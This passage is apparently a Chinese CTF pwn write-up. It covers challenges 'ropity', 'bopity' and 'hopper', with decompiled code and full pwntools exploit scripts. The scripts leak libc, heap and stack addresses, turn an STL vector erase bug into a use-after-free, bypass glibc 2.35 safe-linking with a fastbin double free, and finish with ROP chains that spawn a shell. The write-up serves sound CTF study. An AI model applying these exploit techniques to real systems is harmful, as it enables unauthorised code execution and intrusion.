    b[0x70:0x78] = p64(rsi)
    b[0x68:0x70] = p64(rdi)
    b[0x98:0xA0] = p64(rcx)
    b[0x28:0x30] = p64(r8)
    b[0x30:0x38] = p64(r9)
    b[0x88:0x90] = p64(rdx)

    return b

def setcontext32(libc: ELF, **kwargs) -> (int, bytes):
    got = libc.address + libc.dynamic_value_by_tag("DT_PLTGOT")
    plt_trampoline = libc.address + libc.get_section_by_name(".plt").header.sh_addr
    return got, flat(
        p64(0),
        p64(got + 0x218),
        p64(libc.symbols["setcontext"] + 32),
        p64(plt_trampoline) * 0x40,
        create_ucontext(got + 0x218, rsp=libc.symbols["environ"] + 8, **kwargs),
    )
# e.g. dest, payload = setcontext32.setcontext32(
#         libc, rip=libc.sym["system"], rdi=libc.search(b"/bin/sh").__next__()
#     )

p = connect()

def ext(data, length, _payload):
    sla(b'>', b'4')
    sla(b':', f'{data}')
    sla(b':', f'{length}')
    sla(b':', _payload)

payload = cyclic(0x167) + b'\xeb'
ext(b'b' * 0x8,len(payload) + 1,payload)

ru(b'adoaa')
elf_base = u64(r(6).ljust(8,b'\x00')) - 0x22eb
success(f"elf_base ->{hex(elf_base)}")
elf.address = elf_base

puts_plt = elf.plt['puts']
get_persona = elf.address + 0x1e8b

payload = cyclic(0x167) + p64(puts_plt) + p64(elf_base + 0x0000000000022E6)
ext(b'b' * 0x8, len(payload) + 1, payload)

ru(b'ved!')
ru("dnaadoaa")
rl()
libc_base = unpack(r(6) + b'\x00' * 2) - 0x62050
success(f'LIBC BASE --> {hex(libc_base)}')

pop_rdi_ret = libc_base + 0x000000000002a3e5
system = libc_base + libc.sym['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))
ret = libc_base + 0x00000000000baaf9

payload = cyclic(0x167) + p64(pop_rdi_ret) + p64(binsh) + p64(ret) + p64(system)
ext(b'b' * 0x8,len(payload) + 1,payload)

p.interactive()
```

## bopity

和ropity逻辑一样

## hopper

```python
int __cdecl __noreturn main(int argc, const char **argv, const char **envp)
{
  __int64 v3; // rax
  int v4; // [rsp+Ch] [rbp-54h] BYREF
  char v5[32]; // [rsp+10h] [rbp-50h] BYREF
  char v6[24]; // [rsp+30h] [rbp-30h] BYREF
  unsigned __int64 v7; // [rsp+48h] [rbp-18h]

  v7 = __readfsqword(0x28u);
  std::vector<char *>::vector(v5, argv, envp);
  std::vector<int>::vector(v6);
  setbuf(stdin, 0LL);
  setbuf(stdout, 0LL);
  v3 = std::operator<<<std::char_traits<char>>(&std::cout, "welcome!");
  std::ostream::operator<<(v3, &std::endl<char,std::char_traits<char>>);
  while ( 1 )
  {
    while ( 1 )
    {
      menu();
      std::istream::operator>>(&std::cin, &v4);
      if ( v4 != 3 )
        break;
      clean(v5, v6);
      show(v5, v6);
    }
    if ( v4 > 3 )
      break;
    if ( v4 == 1 )
    {
      alloc(v5, v6);
    }
    else
    {
      if ( v4 != 2 )
        break;
      clean(v5, v6);
      remove(v5, v6);
    }
  }
  exit(0);
}

unsigned __int64 __fastcall clean(__int64 a1, __int64 a2)
{
  int i; // [rsp+1Ch] [rbp-34h]
  __int64 v4; // [rsp+20h] [rbp-30h] BYREF
  __int64 v5; // [rsp+28h] [rbp-28h] BYREF
  __int64 v6; // [rsp+30h] [rbp-20h] BYREF
  unsigned __int64 v7; // [rsp+38h] [rbp-18h]

  v7 = __readfsqword(0x28u);
  for ( i = 0; i < (unsigned __int64)std::vector<int>::size(a2); ++i )
  {
    if ( *(_DWORD *)std::vector<int>::operator[](a2, i) == -1 )
    {
      v4 = std::vector<int>::begin(a2);
      v5 = __gnu_cxx::__normal_iterator<int *,std::vector<int>>::operator+(&v4, i);
      __gnu_cxx::__normal_iterator<int const*,std::vector<int>>::__normal_iterator<int *>(&v6, &v5);
      std::vector<int>::erase(a2, v6);
      v4 = std::vector<char *>::begin(a1);
      v5 = __gnu_cxx::__normal_iterator<char **,std::vector<char *>>::operator+(&v4, i);
      __gnu_cxx::__normal_iterator<char * const*,std::vector<char *>>::__normal_iterator<char **>(&v6, &v5);
      std::vector<char *>::erase(a1, v6);
    }
  }
  return v7 - __readfsqword(0x28u);
}

unsigned __int64 __fastcall show(__int64 a1)
{
  unsigned __int64 v1; // rbx
  _QWORD *v3; // rax
  int v5; // [rsp+14h] [rbp-1Ch] BYREF
  unsigned __int64 v6; // [rsp+18h] [rbp-18h]

  v6 = __readfsqword(0x28u);
  printf("idx> ");
  std::istream::operator>>(&std::cin, &v5);
  if ( v5 >= 0 )
  {
    v1 = v5;
    if ( v1 < std::vector<char *>::size(a1) )
    {
      std::operator<<<std::char_traits<char>>(&std::cout, "data: ");
      v3 = (_QWORD *)std::vector<char *>::operator[](a1, v5);
      std::operator<<<std::char_traits<char>>(&std::cout, *v3);
    }
  }
  return v6 - __readfsqword(0x28u);
}

unsigned __int64 __fastcall alloc(__int64 a1, __int64 a2)
{
  __int64 v2; // rax
  FILE *v3; // r12
  int v4; // ebx
  __int64 v5; // rax
  char **v6; // rax
  int n; // [rsp+1Ch] [rbp-24h] BYREF
  void *v9; // [rsp+20h] [rbp-20h] BYREF
  unsigned __int64 v10; // [rsp+28h] [rbp-18h]

  v10 = __readfsqword(0x28u);
  std::operator<<<std::char_traits<char>>(&std::cout, "size> ");
  std::istream::operator>>(&std::cin, &n);
  v9 = malloc(n);
  std::vector<char *>::push_back(a1, &v9);
  std::vector<int>::push_back(a2, &n);
  std::operator<<<std::char_traits<char>>(&std::cout, "content> ");
  v2 = std::numeric_limits<long>::max();
  std::istream::ignore((std::istream *)&std::cin, v2, 10);
  v3 = stdin;
  v4 = n;
  v5 = std::vector<char *>::size(a1);
  v6 = (char **)std::vector<char *>::operator[](a1, v5 - 1);
  fgets(*v6, v4, v3);
  return v10 - __readfsqword(0x28u);
}

unsigned __int64 __fastcall remove(__int64 a1, __int64 a2)
{
  unsigned __int64 v2; // rbx
  void **v4; // rax
  __int64 v5; // rax
  int v7; // [rsp+14h] [rbp-1Ch] BYREF
  unsigned __int64 v8; // [rsp+18h] [rbp-18h]

  v8 = __readfsqword(0x28u);
  printf("idx> ");
  std::istream::operator>>(&std::cin, &v7);
  if ( v7 >= 0 )
  {
    v2 = v7;
    if ( v2 < std::vector<char *>::size(a1) )
    {
      v4 = (void **)std::vector<char *>::operator[](a1, v7);
      free(*v4);
      *(_DWORD *)std::vector<int>::operator[](a2, v7) = -1;
      v5 = std::operator<<<std::char_traits<char>>(&std::cout, "memory deleted");
      std::ostream::operator<<(v5, &std::endl<char,std::char_traits<char>>);
    }
  }
  return v8 - __readfsqword(0x28u);
}
```

第一次做stl迭代器安全相关的题

漏洞出在clean函数这边，这里的逻辑其实是 在循环chunklist.earse(chunklist.being() + i) sizelist.earse(list.being() + i) ，如果存在连续的size == -1的堆块，第一次earse的时候 容器的大小发生了变化，所以earse后的i就不是 earse前的 i了。是 i + 1，然后alloc的时候，输入size -1是能正常的push_back到sizelist里面的，所以可以通过这个漏洞去构造出uaf

```
unsigned __int64 __fastcall clean(__int64 a1, __int64 a2)
{
  int i; // [rsp+1Ch] [rbp-34h]
  __int64 v4; // [rsp+20h] [rbp-30h] BYREF
  __int64 v5; // [rsp+28h] [rbp-28h] BYREF
  __int64 v6; // [rsp+30h] [rbp-20h] BYREF
  unsigned __int64 v7; // [rsp+38h] [rbp-18h]

  v7 = __readfsqword(0x28u);
  for ( i = 0; i < (unsigned __int64)std::vector<int>::size(a2); ++i )
  {
    if ( *(_DWORD *)std::vector<int>::operator[](a2, i) == -1 )
    {
      v4 = std::vector<int>::begin(a2);
      v5 = __gnu_cxx::__normal_iterator<int *,std::vector<int>>::operator+(&v4, i);
      __gnu_cxx::__normal_iterator<int const*,std::vector<int>>::__normal_iterator<int *>(&v6, &v5);
      std::vector<int>::erase(a2, v6);
      v4 = std::vector<char *>::begin(a1);
      v5 = __gnu_cxx::__normal_iterator<char **,std::vector<char *>>::operator+(&v4, i);
      __gnu_cxx::__normal_iterator<char * const*,std::vector<char *>>::__normal_iterator<char **>(&v6, &v5);
      std::vector<char *>::erase(a1, v6);
    }
  }
  return v7 - __readfsqword(0x28u);
}
```

首先是glibc 2.35 构造任意地址写的原语需要泄露堆地址去绕开safe link, 泄露堆地址和 libc的地址，通过unsortedbin泄露libc的地址，可以直接申请一个很大的chunk然后free掉，这样就直接进unsortedbin了，不用填满tcache.

因为cout是读到换行就不读了，所以不能通过fastbin double free直接去泄露environ的值，但？直接写vector成员指针的值也可以？覆盖vector[0] 为 environ的地址然后show就能泄露栈地址了，泄露栈地址后再fastbin double free一次写返回地址然后打rop去getshell

exp

```c
from pwn import *
# from LibcSearcher import *
import itertools
import ctypes

context(os='linux', arch='amd64', log_level='debug')

is_debug = 1
IP = "47.100.139.115"
PORT = 30708

elf = context.binary = ELF('./vuln')
libc = elf.libc

def connect():
    return remote(IP, PORT) if not is_debug else process()

g = lambda x: gdb.attach(x)
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x, y: p.sendafter(x, y)
sla = lambda x, y: p.sendlineafter(x, y)
r = lambda x=None: p.recv() if x is None else p.recv(x)
rl = lambda: p.recvline()
ru = lambda x: p.recvuntil(x)
r_leak_libc_64 = lambda: u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
r_leak_libc_32 = lambda: u32(p.recvuntil(b'\xf7')[-4:])

def create_ucontext(
    src: int,
    rsp=0,
    rbx=0,
    rbp=0,
    r12=0,
    r13=0,
    r14=0,
    r15=0,
    rsi=0,
    rdi=0,
    rcx=0,
    r8=0,
    r9=0,
    rdx=0,
    rip=0xDEADBEEF,
) -> bytearray:
    b = bytearray(0x200)
    b[0xE0:0xE8] = p64(src)  # fldenv ptr
    b[0x1C0:0x1C8] = p64(0x1F80)  # ldmxcsr

    b[0xA0:0xA8] = p64(rsp)
    b[0x80:0x88] = p64(rbx)
    b[0x78:0x80] = p64(rbp)
    b[0x48:0x50] = p64(r12)
    b[0x50:0x58] = p64(r13)
    b[0x58:0x60] = p64(r14)
    b[0x60:0x68] = p64(r15)

    b[0xA8:0xB0] = p64(rip)  # ret ptr
    b[0x70:0x78] = p64(rsi)
    b[0x68:0x70] = p64(rdi)
    b[0x98:0xA0] = p64(rcx)
    b[0x28:0x30] = p64(r8)
    b[0x30:0x38] = p64(r9)
    b[0x88:0x90] = p64(rdx)

    return b

def setcontext32(libc: ELF, **kwargs) -> (int, bytes):
    got = libc.address + libc.dynamic_value_by_tag("DT_PLTGOT")
    plt_trampoline = libc.address + libc.get_section_by_name(".plt").header.sh_addr
    return got, flat(
        p64(0),
        p64(got + 0x218),
        p64(libc.symbols["setcontext"] + 32),
        p64(plt_trampoline) * 0x40,
        create_ucontext(got + 0x218, rsp=libc.symbols["environ"] + 8, **kwargs),
    )
# e.g. dest, payload = setcontext32.setcontext32(
#         libc, rip=libc.sym["system"], rdi=libc.search(b"/bin/sh").__next__()
#     )

p = connect()

def alloc(sz, content):
  sla(b"> ", b"1")
  sla(b"> ", str(sz).encode())
  if sz > 0:
    sla(b"> ", content)
  else:
    ru(b"> ")

def free(idx):
  sla(b"> ", b"2")
  sla(b"> ", str(idx).encode())

def show(idx):
  sla(b"> ", b"3")
  sla(b"> ", str(idx).encode())

alloc(-1, b"") # 0
alloc(-1, b"") # 1
alloc(0x88, b"fakechunk") # 2
# g(p)
free(1) # free 2
show(0) # show 2

ru(b"data: ")
heap_base = (u64(r(5).ljust(8,b'\x00')) << 12) - (0x5df8b4e9b000 - 0x5df8b4e8a000)
success(hex(heap_base))

show(0) # clean up vector

alloc(-1, b"") # 0
alloc(-1, b"") # 1
alloc(0x1000, b"fakechunk") # 2
alloc(0x100, b"padding") # 3
# g(p)
free(1) # free 2
show(0) # show 0

ru(b"data: ")
libc_base = u64(r(6).ljust(8,b'\x00')) - (0x7b6ad2c1ace0 - 0x7b6ad2a00000)
success(hex(libc_base))

free(0)
show(0) # clean up vector

for i in range(7):
  alloc(0x68, b"padding tcache")
for i in range(2**9+2**8):
  alloc(-1, b"")
for i in range(2):
  alloc(0x68, b"fastbin")
for i in range(7):
  free(0)

# double free
free(3)
free(2)
free(0)

for n in range(7):
  alloc(0x68, b"a")

environ = libc_base + 0x222200
vector_target = heap_base + 0x14910
pos = heap_base + 0x12950
payload = (pos >> 12) ^ (vector_target)

alloc(0x68,p64(payload)) # A
alloc(0x68,"BBBBBBBB")
alloc(0x68,p64(payload)) # A
alloc(0x68,p64(environ) + p64(environ)) # coverage vector[0] [1]

show(0)
ru(b"data: ")
stack = u64(r(6).ljust(8,b'\x00'))
success(hex(stack))

for i in range(7):
  alloc(0x78,"padding tcache2")
for i in range(2**9+2**8):
  alloc(-1, b"")
for i in range(2):
  alloc(0x78,"fastbin")
for i in range(7):
  free(11)

# double free
free(14)
free(13)
free(11)

for n in range(7):
  alloc(0x78, b"a")

pos = heap_base + 0x12db0
rbp = stack - (0x7ffd4b8f6098 - 0x7ffd4b8f5f08) - 0x8
success(hex(rbp))
payload = (pos >> 12) ^ (rbp)

alloc(0x78,p64(payload))
alloc(0x78,"BBBBBBBB")
alloc(0x78,p64(payload))

ret = libc_base + 0x00000000000baaf9 # xor rax,rax; ret
pop_rdi_ret = libc_base + 0x000000000002a3e5
system = libc_base + libc.sym['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))

payload = b'a' * 0x8 + p64(pop_rdi_ret) + p64(binsh) + p64(ret) + p64(system)

# g(p)

alloc(0x78,payload)

p.interactive()
```

Ciallo～(∠・ω< )⌒★
